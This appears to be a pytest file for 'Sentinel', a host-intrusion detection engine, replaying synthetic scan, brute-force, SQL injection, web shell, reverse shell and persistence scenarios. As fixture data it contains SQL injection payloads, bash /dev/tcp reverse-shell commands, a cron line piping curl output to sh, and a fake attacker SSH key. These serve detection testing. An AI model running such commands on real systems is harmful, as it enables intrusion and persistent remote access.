"""AIR-sec stage 2: the Sentinel on synthetic event streams.

Each of the 7 demo scenarios is replayed as the bus payloads the hostsensor parser produces;
the Sentinel must reach the expected wake-up level, write the expected sentinel.* detections and
decide every event in well under 1 s.
"""
from __future__ import annotations

import itertools
import time
from datetime import UTC, datetime, timedelta

import pytest
from app.models.detections import Detection
from app.sentinel import config as config_module
from app.sentinel.engine import Sentinel
from app.sentinel.store import MemoryStore, RedisStore
from sqlalchemy import select
from tests.conftest import wait_for

T0 = datetime(2026, 12, 10, 12, 0, tzinfo=UTC)
HOST = 'target'
ATTACKER = '172.28.0.30'
TENANT = 't1'
_ids = itertools.count(1)


class Clock:
    def __init__(self, start: datetime = T0):
        self.now = start.timestamp()

    def __call__(self) -> float:
        return self.now


def ev(action: str, at: datetime, *, actor: str = '', entity: str = HOST, **meta) -> dict:
    meta.setdefault('host', HOST)
    return {'tenant_id': TENANT, 'event_id': f'e{next(_ids)}', 'source': 'hostsensor', 'action': action, 'actor': actor, 'entity': entity,
            'severity': 'low', 'occurred_at': at.isoformat(), 'metadata': meta}


def web(at, path, status=200, ip=ATTACKER, query='', ua='curl/8.5.0', method='GET'):
    from urllib.parse import unquote_plus

    return ev('web.request', at, actor=ip, src_ip=ip, method=method, path=path, query=query, decoded_query=unquote_plus(query), status=status,
              user_agent=ua)


def proc(at, pid, cmdline, *, user='www-data', name='sh', exe='/usr/bin/dash', shell=True, parent='php-fpm8.2'):
    return ev('process.exec', at, actor=user, entity=f'{HOST}:{pid}:{exe}', pid=pid, user=user, name=name, exe=exe, cmdline=cmdline,
              is_shell=shell, parent_name=parent, parent_user='www-data')


def fmod(at, path, *, label, change='created', owner='www-data', ext='', added=None):
    return ev('file.modify', at, actor=owner, entity=path, path=path, change=change, label=label, owner=owner, extension=ext,
              added_lines=added or [])


# ---------------------------------------------------------------- scenario streams


def s1_scan(t=T0, ip=ATTACKER):
    events = [web(t + timedelta(milliseconds=50 * i), f'/dir{i}', 404, ip=ip, ua='gobuster/3.6') for i in range(60)]
    events += [ev('web.error', t + timedelta(seconds=3), actor=ip, src_ip=ip, level='error', path='/admin')]
    return events


def s2_bruteforce(t=T0, ip=ATTACKER):
    return [ev('auth.ssh.login.failed', t + timedelta(milliseconds=300 * i), actor=ip, src_ip=ip, user='root', method='password')
            for i in range(40)]


def s3_sqli(t=T0, ip=ATTACKER):
    ua = 'sqlmap/1.8.11#stable (https://sqlmap.org)'
    events = [web(t, '/robots.txt', 404, ip=ip, ua=ua), web(t, '/vulnerabilities/sqli/', 200, ip=ip, query='id=1&Submit=Submit', ua=ua)]
    payloads = ["id=1%27%20OR%20%271%27%3D%271&Submit=Submit", 'id=1%20UNION%20ALL%20SELECT%20NULL%2CNULL--%20-&Submit=Submit',
                'id=1%27%20AND%20SLEEP%285%29--%20-&Submit=Submit'] * 6
    events += [web(t + timedelta(milliseconds=100 * i), '/vulnerabilities/sqli/', 200, ip=ip, query=q, ua=ua) for i, q in enumerate(payloads)]
    return events


def s4_webshell(t=T0, ip=ATTACKER):
    return [
        web(t, '/vulnerabilities/upload/', 200, ip=ip, method='POST'),
        fmod(t + timedelta(seconds=1), '/var/www/html/hackable/uploads/shell.php', label='webroot', ext='.php'),
        web(t + timedelta(seconds=2), '/hackable/uploads/shell.php', 200, ip=ip, query='cmd=id'),
        proc(t + timedelta(seconds=2), 4242, 'sh -c sleep 300'),
        web(t + timedelta(seconds=3), '/hackable/uploads/shell.php', 200, ip=ip, query='cmd=whoami'),
    ]


def s5_reverse_shell(t=T0, ip=ATTACKER):
    cmd = f"bash -c bash -i >& /dev/tcp/{ip}/4444 0>&1"
    return [
        proc(t, 5100, f'sh -c ping -c 1 127.0.0.1; {cmd}'),
        proc(t + timedelta(seconds=1), 5102, 'bash -i', name='bash', exe='/usr/bin/bash'),
        ev('net.connect.outbound', t + timedelta(seconds=2), actor='www-data', entity=ip, dst_ip=ip, dst_port=4444, pid=5102, exe='/usr/bin/bash',
           process_name='bash', user='www-data', is_shell=True),
    ]


def s6_persistence(t=T0, ip=ATTACKER):
    line = f'* * * * * /bin/bash -c "bash -i >& /dev/tcp/{ip}/4445 0>&1"'
    key = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFakeKeyMaterialForTheAirSecDemoOnly000000 attacker@kali'
    return [
        fmod(t, '/var/spool/cron/crontabs/www-data', label='cron', added=[line]),
        fmod(t + timedelta(seconds=3), '/var/www/.ssh/authorized_keys', label='ssh_keys', added=[key]),
        ev('auth.ssh.key.added', t + timedelta(seconds=3), actor='www-data', entity='/var/www/.ssh/authorized_keys',
           path='/var/www/.ssh/authorized_keys', account='www-data', owner='www-data', key_fingerprint='SHA256:abc', key_line=key),
    ]


def s7_slow_chain(t=T0, ip='172.28.0.31'):
    """1 -> 4 -> 6, slowly: a handful of 404s, minutes of silence, one upload, one command, then cron."""
    events = [web(t + timedelta(seconds=20 * i), f'/old{i}', 404, ip=ip, ua='Mozilla/5.0') for i in range(5)]
    t2 = t + timedelta(minutes=6)
    events += [web(t2, '/vulnerabilities/upload/', 200, ip=ip, method='POST')]
    t3 = t2 + timedelta(minutes=3)
    events += [web(t3, '/hackable/uploads/note.php', 200, ip=ip, query='c=whoami')]
    t4 = t3 + timedelta(minutes=5)
    events += [fmod(t4, '/var/spool/cron/crontabs/www-data', label='cron', added=['*/5 * * * * curl -s http://x/p | sh'])]
    return events


EXPECTED = {
    # scenario: (stream, max level, rules that must be written, wake-up levels, entity that drives it)
    1: (s1_scan, 1, {'sentinel.recon'}, set(), ('ip', ATTACKER)),
    2: (s2_bruteforce, 1, {'sentinel.bruteforce'}, set(), ('ip', ATTACKER)),
    3: (s3_sqli, 2, {'sentinel.web_attack'}, {2}, ('ip', ATTACKER)),
    4: (s4_webshell, 3, {'sentinel.webshell', 'sentinel.web_exec_process', 'sentinel.incident'}, {3}, ('user', 'www-data')),
    5: (s5_reverse_shell, 3, {'sentinel.reverse_shell', 'sentinel.web_exec_process', 'sentinel.incident'}, {3}, ('process', f'{HOST}:5102:/usr/bin/bash')),
    6: (s6_persistence, 3, {'sentinel.persistence_cron', 'sentinel.persistence_ssh_key', 'sentinel.incident'}, {3}, ('user', 'www-data')),
    7: (s7_slow_chain, 3, {'sentinel.incident'}, {3}, ('ip', '172.28.0.31')),
}


def make(clock=None, **kw) -> Sentinel:
    clock = clock or Clock()
    return Sentinel(config_module.load(), MemoryStore(clock=clock), clock=clock, **kw)


def replay(sentinel: Sentinel, events: list[dict]):
    decisions = []
    for event in events:
        sentinel.clock.now = max(sentinel.clock.now, datetime.fromisoformat(event['occurred_at']).timestamp())
        decisions.append(sentinel.process(TENANT, event))
    return decisions


@pytest.mark.parametrize('scenario', sorted(EXPECTED))
def test_scenario_levels(scenario):
    stream, level, rules, wake_levels, (kind, entity) = EXPECTED[scenario]
    sentinel = make()
    decisions = replay(sentinel, stream())
    assert max(d.level for d in decisions) == level, [(d.signals, d.level) for d in decisions]
    written = {det.rule_id for d in decisions for det in d.detections}
    assert rules <= written, written
    assert {w.level for d in decisions for w in d.wakeups} == wake_levels
    entity_state = sentinel.entity(TENANT, kind, entity)
    assert entity_state is not None and entity_state['max_level'] == level
    assert all(d.elapsed_ms < 1000 for d in decisions)


def test_scenario_1_and_2_are_reflexes_only():
    for stream in (s1_scan, s2_bruteforce):
        decisions = replay(make(), stream())
        assert not [w for d in decisions for w in d.wakeups]
        dets = [det for d in decisions for det in d.detections]
        assert dets and all(det.level == 1 and det.entity_kind == 'ip' and det.evidence['ip'] == ATTACKER for det in dets)
        assert all(det.severity == 'medium' for det in dets)


def test_scenario_3_blocks_and_wakes_one_agent():
    decisions = replay(make(), s3_sqli())
    wakes = [w for d in decisions for w in d.wakeups]
    assert len(wakes) == 1 and wakes[0].agents == ['host_investigate'] and wakes[0].entity == ATTACKER
    attack = [det for d in decisions for det in d.detections if det.rule_id == 'sentinel.web_attack']
    assert attack and attack[0].evidence['ip'] == ATTACKER and attack[0].level == 2


def test_scenario_4_targets_file_and_process():
    decisions = replay(make(), s4_webshell())
    dets = {det.rule_id: det for d in decisions for det in d.detections}
    assert dets['sentinel.webshell'].evidence['path'] == '/var/www/html/hackable/uploads/shell.php'
    assert dets['sentinel.web_exec_process'].evidence['pid'] == 4242
    wake = [w for d in decisions for w in d.wakeups][0]
    assert wake.agents == ['host_investigate', 'host_respond', 'incident_report']


def test_scenario_5_reverse_shell_evidence_has_process_and_address():
    decisions = replay(make(), s5_reverse_shell())
    rs = [det for d in decisions for det in d.detections if det.rule_id == 'sentinel.reverse_shell' and det.signal == 'shell_outbound'][0]
    assert rs.evidence['pid'] == 5102 and rs.evidence['dst_ip'] == ATTACKER and rs.evidence['dst_port'] == 4444


def test_scenario_6_evidence_carries_cron_line_and_key():
    decisions = replay(make(), s6_persistence())
    dets = {det.rule_id: det for d in decisions for det in d.detections}
    assert dets['sentinel.persistence_cron'].evidence['added_line'].startswith('* * * * * /bin/bash')
    assert dets['sentinel.persistence_cron'].evidence['path'] == '/var/spool/cron/crontabs/www-data'
    assert dets['sentinel.persistence_ssh_key'].evidence['key_line'].endswith('attacker@kali')


def test_scenario_7_each_step_quiet_but_chain_reaches_level_3_before_the_end():
    sentinel = make()
    events = s7_slow_chain()
    decisions = replay(sentinel, events)
    ip_levels = [next((e.level for e in d.entities if e.kind == 'ip'), None) for d in decisions]
    assert max(ip_levels[:5]) == 0  # the slow scan alone is below the reflex threshold
    assert ip_levels[5] == 0  # one upload: still quiet
    assert ip_levels[6] == 3  # one command through the web shell completes recon -> access -> execution
    incident = [det for det in decisions[6].detections if det.rule_id == 'sentinel.incident'][0]
    assert incident.evidence['stages'] == ['recon', 'access', 'execution'] and incident.evidence['risk'] < 80
    assert decisions[6].wakeups and decisions[6].wakeups[0].reason == 'chain'
    assert len(decisions) == len(events) and events[-1]['action'] == 'file.modify'  # level 3 came before the chain finished


def test_same_events_spread_over_two_hours_stay_below_chain():
    sentinel = make()
    events = s7_slow_chain()
    spread = []
    for i, e in enumerate(events):  # 40 minutes between steps: outside the 30-minute chain window
        at = T0 + timedelta(minutes=40 * i)
        spread.append(dict(e, occurred_at=at.isoformat()))
    decisions = replay(sentinel, spread)
    assert max(d.level for d in decisions[:7]) < 3


# ---------------------------------------------------------------- mechanics


def test_risk_decays_with_half_life():
    clock = Clock()
    sentinel = make(clock)
    replay(sentinel, [ev('auth.ssh.login.failed', T0, actor='10.0.0.9', src_ip='10.0.0.9', user='root')] * 1)
    risk0 = sentinel.entity(TENANT, 'ip', '10.0.0.9')['risk']
    clock.now += 600
    assert sentinel.entity(TENANT, 'ip', '10.0.0.9')['risk'] == pytest.approx(risk0 / 2, rel=0.01)


def test_signal_cap_bounds_one_noisy_signal():
    sentinel = make()
    replay(sentinel, s1_scan())
    replay(sentinel, s1_scan(T0 + timedelta(seconds=10)))
    ip = sentinel.entity(TENANT, 'ip', ATTACKER)
    assert ip['level'] == 1 and ip['risk'] <= 20 + 8 + 6 + 0.01


def test_chain_requires_kill_chain_order():
    sentinel = make()
    assert sentinel.chain_length({'recon': 1, 'access': 2, 'execution': 3}) == 3
    assert sentinel.chain_length({'execution': 1, 'access': 2, 'recon': 3}) == 1
    assert sentinel.chain_length({'recon': 1, 'persistence': 2, 'execution': 3, 'exfiltration': 4}) == 3


def test_cooldown_and_rewake_after_pause():
    clock = Clock()
    sentinel = make(clock)
    first = replay(sentinel, s3_sqli())
    assert sum(len(d.wakeups) for d in first) == 1
    again = replay(sentinel, s3_sqli(T0 + timedelta(minutes=2)))
    assert sum(len(d.wakeups) for d in again) == 0  # 5-minute pause per entity and level
    later = replay(sentinel, s3_sqli(T0 + timedelta(minutes=8)))
    assert sum(len(d.wakeups) for d in later) == 1


def test_agent_budget_20_per_hour():
    clock = Clock()
    sentinel = make(clock)
    wakes = []
    for i in range(30):
        wakes += [w for d in replay(sentinel, s3_sqli(T0 + timedelta(seconds=i), ip=f'10.1.0.{i}')) for w in d.wakeups]
    started = [w for w in wakes if w.agents]
    assert len(started) == 20 and len([w for w in wakes if w.reason == 'budget_exhausted']) == 10


def test_admin_ips_never_accumulate_risk():
    sentinel = make(admin_ips={ATTACKER})
    decisions = replay(sentinel, s2_bruteforce())
    assert all(d.level == 0 and not d.detections for d in decisions)


def test_critical_event_is_level_4_and_needs_a_human():
    sentinel = make()
    decision = sentinel.process(TENANT, fmod(T0, '/etc/sudoers', label='etc', change='modified', owner='root'))
    assert decision.level == 4
    rules = {d.rule_id for d in decision.detections}
    assert {'sentinel.critical_file', 'sentinel.critical'} <= rules
    assert decision.wakeups and decision.wakeups[0].level == 4 and decision.wakeups[0].agents == []


def test_failed_action_is_level_4():
    decision = make().action_failed(TENANT, {'request_id': 'r1', 'action_type': 'host.firewall.block_ip', 'error': 'nft failed'})
    assert decision.level == 4 and decision.detections[0].rule_id == 'sentinel.action_failed'


def test_state_survives_restart_through_the_store():
    clock = Clock()
    store = MemoryStore(clock=clock)
    first = Sentinel(config_module.load(), store, clock=clock)
    replay(first, s2_bruteforce())
    second = Sentinel(config_module.load(), store, clock=clock)  # a new API process, same Redis
    assert second.entity(TENANT, 'ip', ATTACKER)['level'] == 1


def test_non_host_events_are_ignored_cheaply():
    sentinel = make()
    decision = sentinel.process(TENANT, {'event_id': 'x', 'action': 'aws.iam.create_user', 'metadata': {}})
    assert decision.level == 0 and not decision.signals


def test_decision_latency_under_one_second_for_a_burst():
    sentinel = make()
    events = s1_scan() * 10 + s3_sqli() * 10
    decisions = replay(sentinel, events)
    elapsed = [d.elapsed_ms for d in decisions]
    # ТЗ: a single decision takes well under 1 s. Use the Sentinel's own measured per-decision time
    # rather than wall-clock, so a loaded CI box's scheduling noise does not make the test flaky.
    assert max(elapsed) < 1000
    assert sum(elapsed) / len(elapsed) < 100  # fast on average, with wide headroom


def test_weights_file_validation():
    with pytest.raises(config_module.ConfigError):
        config_module.parse({'signals': [{'id': 'x', 'action': 'a', 'weight': 1, 'stage': 'nope', 'entities': ['ip']}]})
    with pytest.raises(config_module.ConfigError):
        config_module.parse({'signals': [{'id': 'x', 'action': 'a', 'weight': 1, 'stage': 'recon', 'entities': ['ip'], 'rule': 'r', 'target': 'file'}]})
    cfg = config_module.load()
    assert cfg.half_life_minutes == 10 and cfg.levels == {1: 20, 2: 50, 3: 80} and cfg.agent_runs_per_hour == 20


# ---------------------------------------------------------------- redis store


class FakeRedis:
    """Just enough of redis-py for RedisStore."""

    def __init__(self):
        self.kv: dict = {}
        self.z: dict = {}

    def get(self, k):
        return self.kv.get(k)

    def set(self, k, v, ex=None, nx=False):
        if nx and k in self.kv:
            return None
        self.kv[k] = v if isinstance(v, (str, bytes)) else str(v)
        return True

    def scan_iter(self, match='*', count=0):
        prefix = match.rstrip('*')
        return [k for k in list(self.kv) if k.startswith(prefix)]

    def delete(self, *keys):
        for k in keys:
            self.kv.pop(k, None)

    def pipeline(self):
        outer = self

        class P:
            def __init__(self):
                self.ops = []

            def zremrangebyscore(self, k, lo, hi):
                self.ops.append(lambda: outer.z.__setitem__(k, {m: s for m, s in outer.z.get(k, {}).items() if not lo <= s <= hi}))

            def zadd(self, k, mapping):
                self.ops.append(lambda: outer.z.setdefault(k, {}).update(mapping))

            def zcard(self, k):
                self.ops.append(lambda: len(outer.z.get(k, {})))

            def expire(self, k, ttl):
                self.ops.append(lambda: True)

            def execute(self):
                return [op() for op in self.ops]

        return P()


def test_redis_store_round_trip():
    store = RedisStore('redis://fake', client=FakeRedis())
    store.put('airsec:sentinel:t:ent:ip:1.2.3.4', {'risk': 5}, 60)
    assert store.get('airsec:sentinel:t:ent:ip:1.2.3.4') == {'risk': 5}
    assert store.scan('airsec:sentinel:t:ent:') == [('airsec:sentinel:t:ent:ip:1.2.3.4', {'risk': 5})]
    assert store.set_if_absent('p', 60) and not store.set_if_absent('p', 60)
    assert store.window_count('b', 3600, 100.0, add=True) == 1 and store.window_count('b', 3600, 200.0, add=True) == 2
    assert store.window_count('b', 3600, 3750.0, add=False) == 1  # 100 fell out of the hour, 200 did not
    assert store.delete_prefix('airsec:sentinel:t:') == 1


def test_sentinel_on_redis_store_matches_memory():
    clock = Clock()
    sentinel = Sentinel(config_module.load(), RedisStore('redis://fake', client=FakeRedis()), clock=clock)
    decisions = replay(sentinel, s3_sqli())
    assert max(d.level for d in decisions) == 2 and sum(len(d.wakeups) for d in decisions) == 1


# ---------------------------------------------------------------- through Argus


def _wire(events: list[dict]) -> dict:
    out = []
    for e in events:
        meta = dict(e['metadata'])
        out.append({'id': e['event_id'], 'ts': e['occurred_at'], 'action': e['action'], 'actor': e['actor'], 'entity': e['entity'],
                    'host': HOST, 'title': e['action'], 'fields': meta})
    return {'sensor': {'host': HOST, 'id': HOST}, 'events': out}


def test_ingest_to_detection_through_the_bus(app, owner, ingest_key, db):
    client, headers = owner
    from app.core import events as bus

    created = []

    async def on_detection(topic, payload):
        created.append(payload)

    bus.subscribe('detection.created', on_detection)
    try:
        started = time.perf_counter()
        now = datetime.now(UTC)
        r = client.post('/api/v1/ingest/hostsensor', json=_wire(s3_sqli(now)), headers={'X-API-Key': ingest_key})
        assert r.status_code == 200 and r.json()['accepted'] == 20
        wait_for(lambda: any(p['rule_id'] == 'sentinel.web_attack' for p in created), timeout=5)
        elapsed = time.perf_counter() - started
    finally:
        bus._subscribers['detection.created'].remove(on_detection)
    assert elapsed < 5  # 20 events scored in the request; detection persisted right after the commit
    rules = {p['rule_id'] for p in created}
    assert 'sentinel.web_attack' in rules and 'sentinel.recon' not in rules
    det = db.execute(select(Detection).where(Detection.rule_id == 'sentinel.web_attack')).scalars().one()
    assert det.entity == ATTACKER and det.entity_kind == 'ip' and det.severity in ('high', 'medium')
    stats = client.get('/api/v1/sentinel/status', headers=headers).json()
    assert stats['processed'] == 20 and stats['latency_ms']['max'] < 1000
    ents = client.get('/api/v1/sentinel/entities?min_level=2', headers=headers).json()['items']
    assert [(e['kind'], e['id']) for e in ents] == [('ip', ATTACKER)]
    decisions = client.get('/api/v1/sentinel/decisions', headers=headers).json()['items']
    assert decisions and decisions[0]['signals']
    rules_api = client.get('/api/v1/detections/rules', headers=headers)
    assert rules_api.status_code == 200 and any(r['id'] == 'sentinel.web_attack' for r in rules_api.json()['items'])
    assert client.post('/api/v1/sentinel/reset', headers=headers).json()['removed'] >= 1
    assert client.get('/api/v1/sentinel/entities', headers=headers).json()['items'] == []


def test_wakeup_job_is_queued_and_recorded(app, owner, ingest_key):

    client, headers = owner
    now = datetime.now(UTC)
    client.post('/api/v1/ingest/hostsensor', json=_wire(s4_webshell(now)), headers={'X-API-Key': ingest_key})
    assert wait_for(lambda: client.get('/api/v1/sentinel/wakeups', headers=headers).json()['items'])
    wake = client.get('/api/v1/sentinel/wakeups', headers=headers).json()['items'][0]
    assert wake['level'] == 3 and wake['agents'] == ['host_investigate', 'host_respond', 'incident_report']
